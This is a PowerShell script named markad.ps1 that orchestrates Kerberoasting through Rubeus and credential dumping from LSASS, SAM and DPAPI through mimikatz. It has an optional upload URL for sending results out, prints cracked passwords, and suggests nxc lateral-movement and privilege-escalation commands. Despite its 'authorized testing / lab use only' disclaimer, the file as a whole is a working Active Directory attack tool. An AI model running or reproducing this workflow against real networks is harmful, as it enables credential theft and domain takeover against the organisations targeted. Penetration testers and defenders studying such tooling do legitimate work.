<#
    markad.ps1  --  one-stop AD attack wizard: Kerberoast, then creds, then "what's next"
    Orchestrates markroast (Kerberoasting) and markkatz (LSASS/SAM/DPAPI via mimikatz)
    into a single guided walkthrough instead of running each tool by hand and
    stitching the results together yourself. Every dead end -- missing tool,
    not elevated, nothing found -- gets a plain-English reason and the exact
    next command to run, so you are never stuck reading a stack trace.

        Authorized security testing / OSCP / HTB lab use only.

    Usage:
        powershell -ep bypass -f markad.ps1                       # guided walkthrough
        powershell -ep bypass -f markad.ps1 -Auto -Wordlist rockyou.txt
        powershell -ep bypass -f markad.ps1 -RubeusPath C:\Tools\Rubeus.exe -MimikatzPath C:\Tools\mimikatz\x64\mimikatz.exe

    Expects markroast.ps1 and markkatz.ps1 either next to this script, or at
    the sibling toolkit layout ..\markroast\markroast.ps1 / ..\markkatz\markkatz.ps1.
    Override either with -RoastScript / -KatzScript if they live elsewhere.
#>

[CmdletBinding()]
param(
    [string]$RubeusPath = "",
    [string]$MimikatzPath = "",
    [string]$RoastScript = "",
    [string]$KatzScript = "",
    [switch]$Auto,
    [switch]$NoColor,
    [string]$Wordlist,
    [string]$UploadUrl,
    [string]$OutDir = "."
)

$ErrorActionPreference = "SilentlyContinue"
$ProgressPreference    = "SilentlyContinue"

# ------------------------------------------------------------------ colour ----
function _c($t, $col) {
    if ($NoColor) { return $t }
    $map = @{ red=31; yel=33; grn=32; cyn=36; mag=35; wht=37; dim=90 }
    "$([char]27)[1;$($map[$col])m$t$([char]27)[0m"
}
function RED($t){_c $t 'red'}; function YEL($t){_c $t 'yel'}; function GRN($t){_c $t 'grn'}
function CYN($t){_c $t 'cyn'}; function MAG($t){_c $t 'mag'}; function DIM($t){_c $t 'dim'}
function Section($t) {
    Write-Host ""
    Write-Host (MAG ("##### " + $t + " " + ("#" * [Math]::Max(2, 55 - $t.Length))))
}
function Step($n, $total, $t) {
    Write-Host ""
    Write-Host (CYN "== Step $n/$total : $t ==")
}

$Interactive = (-not $Auto) -and ([Environment]::UserInteractive) -and (-not [Console]::IsInputRedirected)
function Confirm($prompt, $defaultYes = $true) {
    if (-not $Interactive) { return $defaultYes }
    $suffix = if ($defaultYes) { "[Y/n]" } else { "[y/N]" }
    $ans = Read-Host "  $prompt $suffix"
    if (-not $ans) { return $defaultYes }
    return $ans -match '^[Yy]'
}

# ---------------------------------------------------------- resolve scripts ---
function Resolve-Sibling($explicit, $name, $siblingFolder) {
    if ($explicit) {
        if (Test-Path $explicit) { return $explicit }
        Write-Host (RED "  [x] -$($name)Script path given but not found: $explicit")
        return $null
    }
    $here = Join-Path $PSScriptRoot "$name.ps1"
    if (Test-Path $here) { return $here }
    $sibling = Join-Path (Split-Path -Parent $PSScriptRoot) "$siblingFolder\$name.ps1"
    if (Test-Path $sibling) { return $sibling }
    return $null
}

Write-Host (MAG "  ==== markad :: one-stop AD attack wizard (roast -> creds -> next) ====")

$whoami = "$env:USERDOMAIN\$env:USERNAME"
$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).`
    IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
$inDomain = (Get-CimInstance Win32_ComputerSystem).PartOfDomain
Write-Host "  user: $whoami   elevated: $isAdmin   domain-joined: $inDomain"
if (-not $inDomain) {
    Write-Host (YEL "  [!] This machine doesn't look domain-joined -- Kerberoasting needs a domain session. Continuing anyway in case detection is wrong.")
}

$RoastScript = Resolve-Sibling $RoastScript "markroast" "markroast"
$KatzScript  = Resolve-Sibling $KatzScript  "markkatz"  "markkatz"

if (-not $RoastScript) {
    Write-Host (RED "  [x] markroast.ps1 not found next to this script or at ..\markroast\markroast.ps1.")
    Write-Host (DIM "      Fix: drop markroast.ps1 in this same folder, or pass -RoastScript <path>.")
}
if (-not $KatzScript) {
    Write-Host (RED "  [x] markkatz.ps1 not found next to this script or at ..\markkatz\markkatz.ps1.")
    Write-Host (DIM "      Fix: drop markkatz.ps1 in this same folder, or pass -KatzScript <path>.")
}
if (-not $RoastScript -and -not $KatzScript) {
    Write-Host (RED "  [x] Neither tool is available -- nothing to run. Exiting.")
    exit 1
}

$roastJson = Join-Path $OutDir "markad_roast.json"
$katzJson  = Join-Path $OutDir "markad_katz.json"
$crackedAccounts = @()
$roastRan = $false
$katzRan = $false
$katzHits = 0

# ============================================================ STEP 1: ROAST ===
if ($RoastScript) {
    Step 1 2 "Kerberoasting (works as ANY domain user -- no admin needed)"
    Write-Host (DIM "  Running quiet recon first: no tickets requested yet.")

    # Hashtable splatting (@hashtable), NOT array splatting (@array): an array
    # splat to a script binds POSITIONALLY (each element fills the next
    # positional parameter in order), it does not parse "-Flag value" pairs
    # the way typing them on a command line does. Only @hashtable maps
    # key/value pairs onto named parameters. Confirmed by smoke test: an
    # array splat silently misaligned every argument after the first two.
    $roastCommon = @{}
    if ($RubeusPath) { $roastCommon.RubeusPath = $RubeusPath }
    if ($NoColor)    { $roastCommon.NoColor = $true }
    if ($UploadUrl)  { $roastCommon.UploadUrl = $UploadUrl }

    try {
        & $RoastScript @roastCommon -Scope stats -Auto
        $statsExit = $LASTEXITCODE
    } catch {
        Write-Host (RED "  [x] markroast -Scope stats threw an error: $($_.Exception.Message)")
        Write-Host (DIM "      Try running it directly to see the full error: powershell -ep bypass -f `"$RoastScript`" -Scope stats")
        $statsExit = 1
    }

    if ($statsExit -ne 0) {
        Write-Host (YEL "  [!] Stats pass failed or found nothing -- check the Rubeus path/output above.")
        Write-Host (DIM "      No SPN accounts doesn't mean no Kerberoasting path: also try AS-REP roasting")
        Write-Host (DIM "      (accounts with DontRequirePreauth) with: Rubeus.exe asreproast /format:hashcat")
    } elseif (Confirm "Proceed to request + crack tickets for all Kerberoastable accounts?") {
        $roastRan = $true
        $roastFull = $roastCommon.Clone()
        $roastFull.Scope = "all"
        $roastFull.Json = $roastJson
        if ($Wordlist) { $roastFull.Wordlist = $Wordlist }
        try {
            & $RoastScript @roastFull -Auto
        } catch {
            Write-Host (RED "  [x] markroast -Scope all threw an error: $($_.Exception.Message)")
        }
        if (Test-Path $roastJson) {
            try {
                $roastResult = Get-Content -Raw $roastJson | ConvertFrom-Json
                $crackedAccounts = @($roastResult | Where-Object CrackedPassword)
            } catch {
                Write-Host (YEL "  [i] Couldn't parse $roastJson back -- continuing without cracked-cred context.")
            }
        }
    } else {
        Write-Host (DIM "  Skipped full roast. Re-run any time: powershell -ep bypass -f `"$RoastScript`" -Scope all -Wordlist <wordlist>")
    }
}

# ============================================================ STEP 2: CREDS ===
if ($KatzScript) {
    Step 2 2 "Credential dumping -- LSASS / SAM / DPAPI (needs local admin)"

    if (-not $isAdmin) {
        Write-Host (YEL "  [!] Not elevated -- mimikatz's sekurlsa/lsadump need SeDebugPrivilege as local admin, so skipping markkatz for now.")
        Write-Host ""
        if ($crackedAccounts.Count -gt 0) {
            Write-Host (GRN "  Good news: Kerberoasting already cracked $($crackedAccounts.Count) password(s). Use them:")
            foreach ($a in $crackedAccounts) {
                Write-Host "    * $($a.SamAccountName) : $($a.CrackedPassword)"
                Write-Host "      $(DIM "-> check if this account is local admin here: nxc smb 127.0.0.1 -u $($a.SamAccountName) -p '$($a.CrackedPassword)' --local-auth")"
                Write-Host "      $(DIM "-> or on other hosts: nxc smb <targets> -u $($a.SamAccountName) -p '$($a.CrackedPassword)'")"
            }
            Write-Host ""
            Write-Host (DIM "  If one of those turns out to be local admin, re-run this wizard from an elevated prompt as that user")
            Write-Host (DIM "  (runas /user:$env:USERDOMAIN\<user> powershell, or a fresh RDP session), and Step 2 will run for real.")
        } else {
            Write-Host (DIM "  No cracked creds yet either. Next moves, cheapest first:")
            Write-Host "    1. $(DIM "whoami /priv   -- look for SeImpersonate/SeBackup/SeDebug etc.")"
            Write-Host "    2. $(DIM "Run markpeas-win.ps1 if it's on this box -- ranked local privesc enumeration.")"
            if ($roastRan) {
                Write-Host "    3. $(DIM "Nothing cracked yet from Step 1 -- markroast already printed the exact transfer/crack command above, since hashcat is rarely on the target itself.")"
            } else {
                Write-Host "    3. $(DIM "Re-run Step 1 with -Wordlist <path> if hashcat IS on this box, otherwise it'll tell you how to transfer the hashes off-target.")"
            }
        }
    } else {
        $katzRan = $true
        $katzSplat = @{ Module = "all"; Json = $katzJson }
        if ($MimikatzPath) { $katzSplat.MimikatzPath = $MimikatzPath }
        if ($NoColor)      { $katzSplat.NoColor = $true }
        if ($UploadUrl)    { $katzSplat.UploadUrl = $UploadUrl }
        if ($Wordlist)     { $katzSplat.Wordlist = $Wordlist }
        try {
            & $KatzScript @katzSplat -Auto
        } catch {
            Write-Host (RED "  [x] markkatz threw an error: $($_.Exception.Message)")
            Write-Host (DIM "      Try running it directly to see the full error: powershell -ep bypass -f `"$KatzScript`" -Wizard")
        }
        if (Test-Path $katzJson) {
            try {
                $katzResult = Get-Content -Raw $katzJson | ConvertFrom-Json
                $katzHits = @($katzResult.lsass | Where-Object { $_.NTLM -or $_.Cleartext }).Count +
                            @($katzResult.sam).Count + @($katzResult.dpapi).Count
            } catch {
                Write-Host (YEL "  [i] Couldn't parse $katzJson back -- see markkatz's own output above for results.")
            }
        }
    }
}

# ================================================================== SUMMARY ===
Section "markad Summary"
if ($roastRan) {
    Write-Host "  Kerberoasting : $($crackedAccounts.Count) password(s) cracked"
} else {
    Write-Host "  Kerberoasting : not run to completion (see Step 1 above)"
}
if ($katzRan) {
    Write-Host "  Cred dumping  : $katzHits item(s) recovered"
} elseif (-not $isAdmin) {
    Write-Host "  Cred dumping  : skipped (not elevated)"
} else {
    Write-Host "  Cred dumping  : not run (markkatz.ps1 unavailable)"
}

Write-Host ""
if ($crackedAccounts.Count -eq 0 -and $katzHits -eq 0) {
    Write-Host (DIM "  Nothing usable recovered this pass. If Step 1 was skipped or ran without -Wordlist,")
    Write-Host (DIM "  re-run with -Wordlist <path> to actually crack what Kerberoasting found.")
} else {
    Write-Host (GRN "  You have usable credentials -- loot them into your report before moving laterally.")
}
Write-Host ""
Write-Host (DIM "  markad done.")
